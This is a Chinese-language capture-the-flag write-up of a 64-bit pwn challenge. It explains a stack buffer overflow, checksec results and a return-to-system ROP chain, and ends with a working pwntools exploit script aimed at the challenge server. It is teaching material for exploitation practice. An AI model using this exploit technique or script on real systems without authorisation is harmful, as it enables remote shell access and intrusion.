# 分析

## ida代码

![](asset/PixPin_2026-12-19_22-49-59.png)

![PixPin_2026-12-19_22-50-40](asset/PixPin_2026-12-19_22-50-40.png)



main函数里面调用了vulnerable_function函数

在vulnerable_function函数里面，

buf 只有 128 字节，但 read(0, buf, 0x200) 最多读取 512 字节，因此存在栈缓冲区溢出，最多可越界写入 384 字节。



## 确定填充字节数

在ida中，没有看到特定的后门函数，搜索sh字符串

![](asset/PixPin_2026-12-19_22-55-48.png)



```
.data:0000000000600A90 hint            db '/bin/sh',0
```

在数据段有sh字符串，

而且还有system@plt

![PixPin_2026-12-19_22-58-13](asset/PixPin_2026-12-19_22-58-13.png)

因此考虑构造ROP。

```
qe@zhexue-520:/mnt/g/ctf/ctf2.dasctf.com/pwn/2026/12/19-3$ checksec --file=./cf87893f7b19a099b23a7ddaeb922a3c675a5d93fb91e4bd04a90f30f552eddd
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
No RELRO        No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   68 Symbols        No    0               1               ./cf87893f7b19a099b23a7ddaeb922a3c675a5d93fb91e4bd04a90f30f552eddd
```

PIE 全称

```
Position Independent Executable
位置无关可执行文件
```

它决定：**程序主体是否每次被加载到随机的内存地址**

因此程序中的代码段、数据段地址通常固定不变。

No PIE 不等于所有地址都固定

1. libc 的加载地址
2. 栈地址
3. 堆地址
4. 动态链接器地址

程序开启 NX，不能简单地执行栈上的 shellcode，因此考虑复用程序已有代码构造 ROP。

程序为 No PIE，主程序中的 gadget、PLT 和全局字符串地址固定，可以直接写入 payload。

128是缓冲区的字节，8个字节是rbp的字节

后面是返回函数的地址，因此是128+8=136的填充数

## 构造ROP

说白了，就是要调用system函数，

system(一个参数)

前面填充完成之后，接下来就是返回地址，需要填入一个返回地址，然后cpu执行，那这个地址的指令是pop rdi,弹出栈顶到rdi

需要sh在栈顶，把这个弹出到rdi，因为rdi是第一个参数的调用寄存器，因此sh的地址放到rdi中

调用system就可以了

因此只需要找到pop rdi的地址，sh字符串的地址，system的地址

```
qe@zhexue-520:/mnt/g/ctf/ctf2.dasctf.com/pwn/2026/12/19-3$ ROPgadget --binary ./cf87893f7b19a099b23a7ddaeb922a3c675a5d93fb91e4bd04a90f30f552eddd | grep "pop rdi"
0x00000000004006b3 : pop rdi ; ret
```

```
qe@zhexue-520:/mnt/g/ctf/ctf2.dasctf.com/pwn/2026/12/19-3$ objdump -d ./cf87893f7b19a099b23a7ddaeb922a3c675a5d93fb91e4bd04a90f30f552eddd | grep -A1 "<system@plt>:"
00000000004004c0 <system@plt>:
  4004c0:       ff 25 9a 05 20 00       jmp    *0x20059a(%rip)        # 600a60 <system@GLIBC_2.2.5>
```

结合前面的图有sh的地址，那可以确定

pop_rdi=0x4006b3

system=0x4004c0

sh=0x600A90

ret不是很关键

## 写代码

```
from  pwn import *
host="4iyfienvmgp4bd45mknctbjpx4.env.ctf2.wetolink.com"
r=remote(host, 9997, ssl=True, sni=host)
payload=b"A"*(128+8)
sh_text_address=p64(0x600A90)
system_function_address=p64(0x4004C0)
return_address=p64(0x4006B3)
ret=p64(0x4006B4)
payload+=return_address
payload+=sh_text_address
payload+=ret
payload+=system_function_address
r.sendlineafter(b'Input:', payload)
r.interactive()
```

关键的三行

```

payload+=return_address
payload+=sh_text_address
payload+=system_function_address
```



